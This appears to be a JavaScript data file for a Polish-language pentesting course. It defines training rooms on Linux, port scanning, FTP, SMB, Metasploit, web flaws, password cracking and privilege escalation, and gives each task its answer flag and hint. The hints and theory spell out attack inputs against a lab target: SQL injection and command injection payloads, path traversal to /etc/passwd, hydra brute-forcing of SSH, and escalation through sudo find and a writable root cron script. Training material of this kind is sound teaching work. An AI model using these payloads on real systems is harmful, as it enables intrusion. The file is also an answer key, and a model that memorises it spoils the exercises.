'use strict';
// Ścieżki, pokoje i zadania. {IP} w tekście zastępowane jest adresem celu.
// Zadanie: [id, pytanie, odpowiedź (lub lista), podpowiedź]. Wielkość liter nie ma znaczenia.
const room = (id, title, level, minutes, theory, tasks) => ({
  id, title, level, minutes, theory,
  tasks: tasks.map(([tid, question, answer, hint]) => ({ id: `${id}.${tid}`, question, answers: [].concat(answer), hint })),
});

const PATHS = [
{
  id: 'fundamenty', title: 'Fundamenty', icon: '🧱', desc: 'Linux, sieci i podglądanie ruchu. Zacznij tutaj, jeśli startujesz od zera.',
  rooms: [
    room('linux', 'Linux: pierwsze kroki', 1, 20, `
<p>Większość serwerów działa na Linuksie, a pentester pracuje w terminalu. Po prawej masz terminal maszyny atakującej. Na cel zalogujesz się przez <b>SSH</b>:</p>
<pre>ssh kursant@{IP}</pre>
<p>Hasło: <code>kursant</code> (przy wpisywaniu nic się nie wyświetla - to normalne). Wyjście: <code>exit</code>.</p>
<p><code>ls -la</code> lista plików (także ukrytych) · <code>cd</code> zmiana katalogu · <code>cat</code> wyświetl plik · <code>grep</code> szukaj tekstu · <code>find</code> szukaj plików · <code>chmod</code> zmień uprawnienia · <code>wc -l</code> policz linie.</p>`, [
      ['kto', 'Zaloguj się na cel. Co wypisze polecenie whoami?', 'kursant', 'ssh kursant@{IP}, hasło kursant, potem whoami'],
      ['ukryty', 'W katalogu domowym jest ukryta flaga. Podaj ją.', 'PA{ukryte_pliki_zaczynaja_sie_kropka}', 'ls -la, potem cat na pliku zaczynającym się od kropki'],
      ['grep', 'W logi/access.log ktoś próbował wejść z tokenem. Znajdź flagę.', 'PA{grep_znajdzie_wszystko}', "grep 'token' logi/access.log"],
      ['linie', 'Ile linii ma plik logi/access.log?', '401', 'wc -l logi/access.log'],
      ['find', 'Gdzieś w projekty/ leży plik z rozszerzeniem .key. Co w nim jest?', 'PA{find_szuka_po_nazwie}', "find . -name '*.key'"],
      ['chmod', 'Pliku dokumenty/zamkniety.txt nie da się przeczytać. Napraw to i podaj flagę.', 'PA{uprawnienia_maja_znaczenie}', 'chmod u+r dokumenty/zamkniety.txt'],
    ]),
    room('siec', 'Sieci: adresy i porty', 1, 15, `
<p>Każda maszyna w sieci ma <b>adres IP</b>. Na jednym adresie działa wiele usług, a rozróżnia je numer <b>portu</b> (np. 22 to SSH, 80 to HTTP). Zapis <code>/24</code> oznacza, że pierwsze 24 bity adresu to numer sieci, a ostatnie 8 bitów numeruje hosty.</p>
<p><code>ip a</code> pokaż swoje adresy · <code>ping -c 3 {IP}</code> sprawdź, czy host żyje · <code>nc {IP} PORT</code> połącz się z usługą i rozmawiaj z nią ręcznie.</p>`, [
      ['interfejs', 'Jak nazywa się interfejs z adresem w sieci laboratorium (ip a)?', 'eth0', 'Szukaj adresu zaczynającego się od 192.168.104.'],
      ['ttl', 'Spinguj cel. Jaka jest wartość ttl w odpowiedzi?', '64', 'ping -c 3 {IP}. TTL 64 to typowy Linux.'],
      ['maska', 'Ile adresów mieści sieć /24?', '256', '2 do potęgi 8'],
      ['ssh', 'Na którym porcie domyślnie działa SSH?', '22', 'Sprawdź: grep -w ssh /etc/services'],
      ['nc', 'Na porcie 1337 celu ktoś czeka na rozmowę. Zdobądź flagę.', 'PA{netcat_to_scyzoryk}', 'nc {IP} 1337 i odpowiedz na pytanie'],
    ]),
    room('ruch', 'Analiza ruchu: tcpdump', 1, 15, `
<p>Protokoły bez szyfrowania (HTTP, FTP, Telnet) przesyłają hasła jawnym tekstem. Kto widzi ruch, ten je czyta. Na serwerze FTP celu leży nagrany ruch:</p>
<pre>curl -O ftp://{IP}/ruch.pcap
tcpdump -r ruch.pcap -A | less</pre>
<p><code>-r</code> czyta z pliku, <code>-A</code> pokazuje treść jako tekst. Z <code>less</code> wychodzisz klawiszem <code>q</code>.</p>`, [
      ['port', 'Na który port szedł nagrany ruch HTTP?', '8000', 'tcpdump -r ruch.pcap -nn'],
      ['login', 'Jakiego loginu użyto w formularzu logowania?', 'ksiegowa', "tcpdump -r ruch.pcap -A | grep login="],
      ['haslo', 'A jakie było hasło (flaga)?', 'PA{http_leci_otwartym_tekstem}', "tcpdump -r ruch.pcap -A | grep haslo="],
    ]),
  ],
},
{
  id: 'rozpoznanie', title: 'Rozpoznanie i usługi', icon: '📡', desc: 'Znajdź otwarte porty i wyciągnij z usług to, co zostawiono bez ochrony.',
  rooms: [
    room('nmap', 'Nmap: skanowanie portów', 1, 20, `
<p>Atak zaczyna się od pytania: co tu w ogóle działa? <b>Nmap</b> sprawdza porty i rozpoznaje usługi.</p>
<pre>nmap {IP}          # 1000 najpopularniejszych portów
nmap -p- {IP}      # wszystkie 65535
nmap -sV {IP}      # wersje usług
nmap -sn 192.168.104.0/24   # które hosty żyją</pre>`, [
      ['sn', 'Która opcja nmap wykrywa żywe hosty bez skanowania portów?', '-sn', 'nmap -h | grep -i "ping scan"'],
      ['ile', 'Przeskanuj wszystkie porty celu. Ile portów TCP jest otwartych?', '8', 'nmap -p- {IP}'],
      ['ftp', 'Jaki program obsługuje FTP (port 21)?', 'vsftpd', 'nmap -sV -p21 {IP}'],
      ['wysoki', 'Usługa na najwyższym porcie przedstawia się flagą. Jaką?', 'PA{skanuj_wszystkie_porty}', 'Domyślny skan jej nie pokaże. nmap -p-, potem nc {IP} PORT'],
    ]),
    room('ftp', 'FTP: otwarte drzwi', 1, 15, `
<p>Serwery FTP bywają skonfigurowane z <b>logowaniem anonimowym</b>: użytkownik <code>anonymous</code>, hasło dowolne.</p>
<pre>ftp {IP}          # potem: ls, get nazwa_pliku, bye
curl ftp://{IP}/  # lista plików jednym poleceniem</pre>`, [
      ['user', 'Jakiej nazwy użytkownika używa się do logowania anonimowego?', 'anonymous', 'Po angielsku: anonimowy'],
      ['flaga', 'Pobierz flaga.txt z serwera FTP.', 'PA{anonimowy_ftp_to_otwarte_drzwi}', 'curl ftp://{IP}/flaga.txt'],
      ['notatka', 'Ktoś zostawił notatkę z hasłem do SSH. Jakie to hasło?', 'Stazysta2026', 'curl ftp://{IP}/notatka_it.txt'],
    ]),
    room('smb', 'SMB: udziały sieciowe', 2, 15, `
<p><b>SMB</b> to udostępnianie plików (Windows, a na Linuksie Samba). Udział bez hasła to częsty błąd.</p>
<pre>smbclient -L //{IP} -N              # lista udziałów, -N = bez hasła
smbclient //{IP}/NAZWA -N           # wejście: ls, get, exit</pre>`, [
      ['udzial', 'Jak nazywa się udział dostępny bez hasła?', 'publiczny', 'smbclient -L //{IP} -N'],
      ['grupa', 'Do jakiej grupy roboczej (workgroup) należy serwer?', 'KOWALSKI', 'rpcclient -U "" -N {IP} -c lsaquery'],
      ['flaga', 'Zdobądź flagę z udziału.', 'PA{smb_bez_hasla}', "smbclient //{IP}/publiczny -N -c 'get flaga.txt'"],
    ]),
    room('msf', 'Metasploit: pierwsze moduły', 2, 20, `
<p><b>Metasploit</b> to zbiór gotowych modułów. Uruchom <code>msfconsole -q</code> (start trwa chwilę).</p>
<pre>search ftp anonymous
use auxiliary/scanner/ftp/ftp_anonymous
show options
set RHOSTS {IP}
run</pre>
<p>Moduły <code>auxiliary/scanner</code> tylko sprawdzają usługi.</p>`, [
      ['szukaj', 'Którym poleceniem szuka się modułów w msfconsole?', 'search', 'Po angielsku: szukaj'],
      ['opcja', 'W której opcji podaje się adres celu?', ['RHOSTS', 'RHOST'], 'show options'],
      ['modul', 'Pełna nazwa modułu sprawdzającego anonimowe logowanie FTP?', ['auxiliary/scanner/ftp/ftp_anonymous', 'auxiliary/scanner/ftp/anonymous'], 'search ftp anonymous (albo search ftp_anonymous)'],
    ]),
  ],
},
{
  id: 'web', title: 'Aplikacje webowe', icon: '🕸️', desc: 'Od nagłówków HTTP po SQL injection. Przyciski 🌐 nad terminalem otwierają strony celu.',
  rooms: [
    room('http', 'HTTP: co widzi przeglądarka', 1, 15, `
<p>Strona to tekst przesłany przez <b>HTTP</b>: nagłówki i treść. Komentarze w HTML i nagłówki często zdradzają więcej, niż autor chciał. Firmowa aplikacja działa na porcie <b>8000</b>.</p>
<pre>curl http://{IP}:8000/       # treść (źródło strony)
curl -I http://{IP}:8000/    # same nagłówki</pre>`, [
      ['server', 'Jaką wartość ma nagłówek Server?', ['KowalskiWeb/1.3', 'KowalskiWeb/1.3 '], 'curl -I'],
      ['zrodlo', 'Programista zostawił coś w źródle strony głównej.', 'PA{czytaj_zrodlo_strony}', 'curl http://{IP}:8000/ i szukaj komentarza'],
      ['naglowek', 'Druga flaga siedzi w nagłówkach odpowiedzi.', 'PA{naglowki_tez_mowia}', 'curl -I http://{IP}:8000/'],
    ]),
    room('enum', 'Enumeracja: ukryte ścieżki', 2, 20, `
<p>Brak linku nie znaczy, że strony nie ma. <code>robots.txt</code> mówi wyszukiwarkom, czego nie indeksować (i przy okazji wskazuje to atakującemu). <b>Gobuster</b> zgaduje ścieżki ze słownika:</p>
<pre>gobuster dir -u http://{IP}:8000/ -w /usr/share/wordlists/dirb/common.txt</pre>`, [
      ['robots', 'Zajrzyj do robots.txt i odwiedź to, czego miał nie widzieć nikt.', 'PA{robots_to_nie_zabezpieczenie}', 'curl http://{IP}:8000/robots.txt'],
      ['katalog', 'Jaki katalog z kopiami znajdzie gobuster?', ['backup', '/backup'], 'Uruchom polecenie z opisu pokoju'],
      ['haslo', 'Jakie hasło do bazy jest w pliku z kopią?', 'Zima2025!', 'curl http://{IP}:8000/backup/config.bak'],
    ]),
    room('sesje', 'Ciasteczka i IDOR', 2, 20, `
<p><b>Ciasteczko</b> to dane, które przeglądarka odsyła serwerowi. Użytkownik może je dowolnie zmienić, więc nie wolno na nim opierać uprawnień.</p>
<pre>curl -i http://{IP}:8000/panel
curl -b 'nazwa=wartosc' http://{IP}:8000/panel</pre>
<p><b>IDOR</b>: serwer pokazuje obiekt o podanym numerze i nie sprawdza, czy masz do niego prawo.</p>`, [
      ['cookie', 'Zostań administratorem panelu i zdobądź flagę.', 'PA{ciasteczko_z_rola_admina}', "Serwer ustawia rola=gosc. Wyślij rola=admin przez curl -b"],
      ['idor', 'Twój profil to id=1. Znajdź profil administratora.', 'PA{idor_cudzy_profil}', 'Spróbuj innych numerów, także zera'],
    ]),
    room('pliki', 'Path traversal', 2, 15, `
<p>Jeśli aplikacja otwiera plik o nazwie podanej przez użytkownika i jej nie filtruje, sekwencja <code>../</code> pozwala wyjść poza katalog.</p>
<pre>curl 'http://{IP}:8000/pliki?nazwa=regulamin.txt'</pre>`, [
      ['passwd', 'Odczytaj /etc/passwd. Jaką powłokę ma konto root?', '/bin/bash', "?nazwa=../../../etc/passwd"],
      ['sekret', 'Poziom wyżej niż katalog z regulaminem leży sekret.txt.', 'PA{wyjscie_poza_katalog}', '?nazwa=../sekret.txt'],
    ]),
    room('sqli', 'SQL injection i sqlmap', 3, 30, `
<p>Gdy dane użytkownika są wklejane prosto do zapytania SQL, można zmienić jego sens. Apostrof zamyka tekst, a <code>-- </code> zamienia resztę w komentarz.</p>
<pre>curl -d "login=...&haslo=x" http://{IP}:8000/login
sqlmap -u 'http://{IP}:8000/produkt?id=1' --batch --tables
sqlmap -u 'http://{IP}:8000/produkt?id=1' --batch --dump -T NAZWA</pre>`, [
      ['login', 'Zaloguj się na /login bez znajomości hasła.', 'PA{logowanie_bez_hasla}', `Jako login: ' OR 1=1 -- (ze spacją na końcu)`],
      ['tabela', 'sqlmap: jak nazywa się tabela z tajemnicami?', 'sekrety', 'sqlmap ... --tables'],
      ['flaga', 'Wyciągnij flagę z tej tabeli.', 'PA{sqlmap_wyciaga_tabele}', 'sqlmap ... --dump -T sekrety'],
    ]),
    room('dvwa', 'DVWA: command injection', 3, 30, `
<p><b>DVWA</b> (port 80) to aplikacja treningowa z wieloma dziurami. Otwórz ją przyciskiem <b>🌐 DVWA</b> nad terminalem.</p>
<p><b>Command injection</b>: aplikacja dokleja twój tekst do polecenia systemowego. Średnik rozpoczyna drugie polecenie.</p>`, [
      ['admin', 'Konto admin ma bardzo popularne hasło. Jakie?', 'password', 'Po angielsku: hasło'],
      ['flaga', 'W menu Command Injection odczytaj /var/www/flag.txt.', 'PA{pierwsza_powloka_na_celu}', '127.0.0.1; cat /var/www/flag.txt'],
      ['gordon', 'W menu SQL Injection wyciągnij hash hasła użytkownika gordonb i złam go.', 'abc123', "1' UNION SELECT user, password FROM users -- , potem john --format=raw-md5"],
    ]),
  ],
},
{
  id: 'hasla', title: 'Hasła i kryptografia', icon: '🔐', desc: 'Kodowanie to nie szyfrowanie, a słabe hasło to brak hasła.',
  rooms: [
    room('krypto', 'Kodowanie i hashowanie', 1, 10, `
<p><b>Kodowanie</b> (base64) da się odwrócić bez klucza, więc niczego nie chroni. <b>Hash</b> (MD5, SHA-256) działa w jedną stronę: można tylko zgadywać wejście i porównywać wynik.</p>
<pre>curl ftp://{IP}/wiadomosc.b64 | base64 -d
echo -n test | md5sum</pre>`, [
      ['b64', 'Zdekoduj wiadomosc.b64 z serwera FTP.', 'PA{base64_to_nie_szyfrowanie}', 'curl ftp://{IP}/wiadomosc.b64 | base64 -d'],
      ['md5', 'Ile znaków szesnastkowych ma hash MD5?', '32', "echo -n test | md5sum"],
      ['odwr', 'Czy hash można zdekodować tak jak base64? (tak/nie)', 'nie', 'Przeczytaj opis jeszcze raz'],
    ]),
    room('john', 'John the Ripper', 2, 15, `
<p><b>John</b> łamie hashe słownikiem: hashuje kolejne hasła i porównuje.</p>
<pre>curl -O ftp://{IP}/hash_marek.txt
curl -O ftp://{IP}/hasla.txt
john --format=raw-md5 --wordlist=hasla.txt hash_marek.txt</pre>`, [
      ['marek', 'Jakie hasło ma marek?', 'dragon', 'john ... --show --format=raw-md5 hash_marek.txt pokaże wynik ponownie'],
    ]),
    room('hydra', 'Hydra: zgadywanie logowania', 2, 20, `
<p><b>Hydra</b> próbuje haseł na działającej usłudze. Robi to wolniej niż John i zostawia ślady w logach. Konto <code>anna</code> ma hasło z listy <code>hasla.txt</code> (FTP).</p>
<pre>hydra -l anna -P hasla.txt ssh://{IP} -t 4</pre>`, [
      ['haslo', 'Jakie hasło do SSH ma anna?', 'sunshine', 'Uruchom polecenie z opisu'],
      ['raport', 'Zaloguj się jako anna i przeczytaj raport.txt.', 'PA{hydra_odgadla_haslo}', 'ssh anna@{IP}, potem cat raport.txt'],
    ]),
  ],
},
{
  id: 'eskalacja', title: 'Eskalacja uprawnień', icon: '👑', desc: 'Masz zwykłe konto. Zostań rootem na trzy sposoby.',
  rooms: [
    room('sudo', 'sudo: za dużo zaufania', 3, 20, `
<p>Masz konto z notatki na FTP: <code>ssh stazysta@{IP}</code>. <code>sudo -l</code> pokazuje, co wolno uruchomić jako root. Wiele programów potrafi uruchamiać inne polecenia (ściąga: GTFOBins).</p>`, [
      ['co', 'Który program stazysta może uruchomić jako root? (pełna ścieżka)', '/usr/bin/find', 'sudo -l'],
      ['flaga', 'Odczytaj /root/flaga_sudo.txt.', 'PA{sudo_find_daje_roota}', 'find ma opcję -exec: sudo find /root -name flaga_sudo.txt -exec cat {} \;'],
    ]),
    room('suid', 'SUID: program z cudzymi prawami', 3, 20, `
<p>Bit <b>SUID</b> sprawia, że program działa z prawami właściciela pliku, a nie osoby, która go uruchomiła.</p>
<pre>find / -perm -4000 -type f 2>/dev/null</pre>`, [
      ['ktory', 'Który program z bitem SUID nie należy do systemu? (pełna ścieżka)', '/usr/local/bin/koder', 'Szukaj w /usr/local'],
      ['flaga', 'Użyj go, by przeczytać /root/flaga_suid.txt.', 'PA{suid_czyta_jak_root}', 'To kopia base64: koder /root/flaga_suid.txt | base64 -d'],
    ]),
    room('cron', 'cron: zadania roota', 3, 20, `
<p><b>cron</b> uruchamia zadania o zadanych porach. Jeśli root uruchamia skrypt, który możesz edytować, wykonasz dowolne polecenie jako root.</p>
<pre>cat /etc/cron.d/*
ls -l /ścieżka/do/skryptu</pre>`, [
      ['skrypt', 'Jaki skrypt uruchamia cron z prawami roota? (pełna ścieżka)', '/opt/kopie/backup.sh', 'cat /etc/cron.d/pa-kopie'],
      ['flaga', 'Spraw, by skrypt udostępnił ci /root/flaga_cron.txt.', 'PA{cron_wykonal_moj_skrypt}', "echo 'cp /root/flaga_cron.txt /tmp/f; chmod 644 /tmp/f' >> /opt/kopie/backup.sh i poczekaj minutę"],
    ]),
  ],
},
];

module.exports = { PATHS };
